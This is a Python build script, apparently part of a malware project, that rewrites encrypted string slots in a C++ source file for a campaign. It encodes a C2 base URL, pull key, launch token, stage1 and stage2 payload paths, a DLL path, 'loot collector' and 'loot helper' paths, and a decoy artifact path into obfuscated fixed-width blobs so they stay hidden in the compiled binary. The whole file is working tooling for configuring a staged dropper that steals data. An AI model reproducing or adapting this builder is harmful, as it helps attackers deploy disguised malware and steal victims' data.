#!/usr/bin/env python3
"""
set_strings.py — rewrite the campaign-value blobs in encoded_strings.cpp.

Rotates the baked fallback values (base URL, pull key, launch token) to the
values from the campaign config, in place, at the same byte width. Round-trip
verifies every rewrite before writing the file back.

Usage:
    python3 tools/set_strings.py --base "http://1.2.3.4:10013" \
        --key "campaign-key" --launch "9f3ac1d7e0b24a"
"""

import argparse
import os
import re
import sys

def stream_key(i):
    seed = 0x37
    return seed & (seed + ((i * 7 + (i >> 2)) & 0x0F))


def encode(plaintext, width=None):
    """Encode a wide string the way StreamDecodeWide expects. Pads with NUL
    wide chars to the slot width — the binary terminates at the first NUL, so
    shorter values are legal, the slot just stays fixed-width."""
    plain = plaintext.encode("utf-16-le")
    if width is not None:
        if len(plain) > width:
            raise ValueError(f"'{plaintext}' needs {len(plain)} bytes, slot is {width}")
        plain = plain + b"\x00" * (width - len(plain))
    return bytes((b + stream_key(i)) & 0xFF for i, b in enumerate(plain))


def decode(encoded):
    raw = bytes((x - stream_key(i)) & 0xFF for i, x in enumerate(encoded))
    if not all(c == 0 or 0x20 <= c <= 0x7E for c in raw):
        raise ValueError("blob does not decode via the stream path")
    text = raw.decode("utf-16-le")
    return text.split("\x00", 1)[0]  # C-string semantics: NUL terminates


def hexlist(data, per_line=16):
    chunks = [",".join(f"0x{b:02X}" for b in data[i:i + per_line]) for i in range(0, len(data), per_line)]
    return ",\n    ".join(chunks)


SLOTS = {
    "kVpsBaseFallback": ("base", "baked base (matches GitHub vps.txt base=)"),
    "kPullKeyFallback": ("key", "baked pull key (matches GitHub vps.txt key=)"),
    "kLaunchTokenFallback": ("launch", "baked launch token (14 chars)"),
    # binder bridge slots (src/binder/binder_strings.cpp)
    "kBinderBaseUrl": ("base", "binder pull base"),
    "kBinderPullKey": ("key", "binder pull key"),
    "kBinderLaunchToken": ("launch", "binder launch token"),
    "kBinderStage1Path": ("stage1_path", "binder stage1 pull path"),
    "kBinderStage2Path": ("stage2_path", "binder stage2 path"),
    "kBinderHostPath": ("host_path", "binder host path"),
    "kBinderDllPath": ("dll_path", "binder dll path"),
    "kBinderBuildId": ("build_id", "binder build id"),
    "kBinderLootPath": ("loot_path", "binder loot collector path"),
    "kBinderLootHelperPath": ("loot_helper_path", "binder loot helper path"),
    "kBinderDecoyPath": ("decoy_path", "binder decoy artifact path"),
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base")
    ap.add_argument("--key")
    ap.add_argument("--launch")
    ap.add_argument("--stage1-path")
    ap.add_argument("--stage2-path")
    ap.add_argument("--host-path")
    ap.add_argument("--dll-path")
    ap.add_argument("--build-id")
    ap.add_argument("--loot-path")
    ap.add_argument("--loot-helper")
    ap.add_argument("--decoy-path")
    ap.add_argument("--cpp", default=None, help="blob source file to rewrite")
    args = ap.parse_args()

    cpp = args.cpp or os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                                   "src", "common", "encoded_strings.cpp")
    src = open(cpp, encoding="utf-8", errors="replace").read()

    argmap = {
        "base": args.base, "key": args.key, "launch": args.launch,
        "stage1_path": args.stage1_path, "stage2_path": args.stage2_path,
        "host_path": args.host_path, "dll_path": args.dll_path,
        "build_id": args.build_id,
        "loot_path": args.loot_path, "loot_helper_path": args.loot_helper,
        "decoy_path": args.decoy_path,
    }
    wanted = {slot: argmap[arg] for slot, (arg, _) in SLOTS.items() if argmap.get(arg) is not None}
    if not wanted:
        print("[!] nothing to rewrite — pass values for the slots to rewrite")
        return

    for slot, plaintext in wanted.items():
        m = re.search(r"const BYTE %s\[\] = \{(.*?)\};" % slot, src, re.S)
        if not m:
            continue  # slot not present in this file — the chain and the
                     # binder have different blob sets, and set_strings is
                     # shared between them
        data = bytes(int(h, 16) for h in re.findall(r"0x([0-9A-Fa-f]{2})", m.group(1)))
        new = encode(plaintext, len(data))  # pad to the fixed slot width
        if decode(new) != plaintext:
            raise SystemExit(f"[!] {slot}: round-trip failed")
        block = f"const BYTE {slot}[] = {{\n    {hexlist(new)}\n}};"
        src = src[:m.start()] + block + src[m.end():]
        print(f"[+] {slot} -> '{plaintext}' ({len(data)} bytes, round-trip ok)")

    open(cpp, "w", encoding="utf-8", newline="").write(src)
    print(f"[+] {cpp} rewritten")


if __name__ == "__main__":
    main()
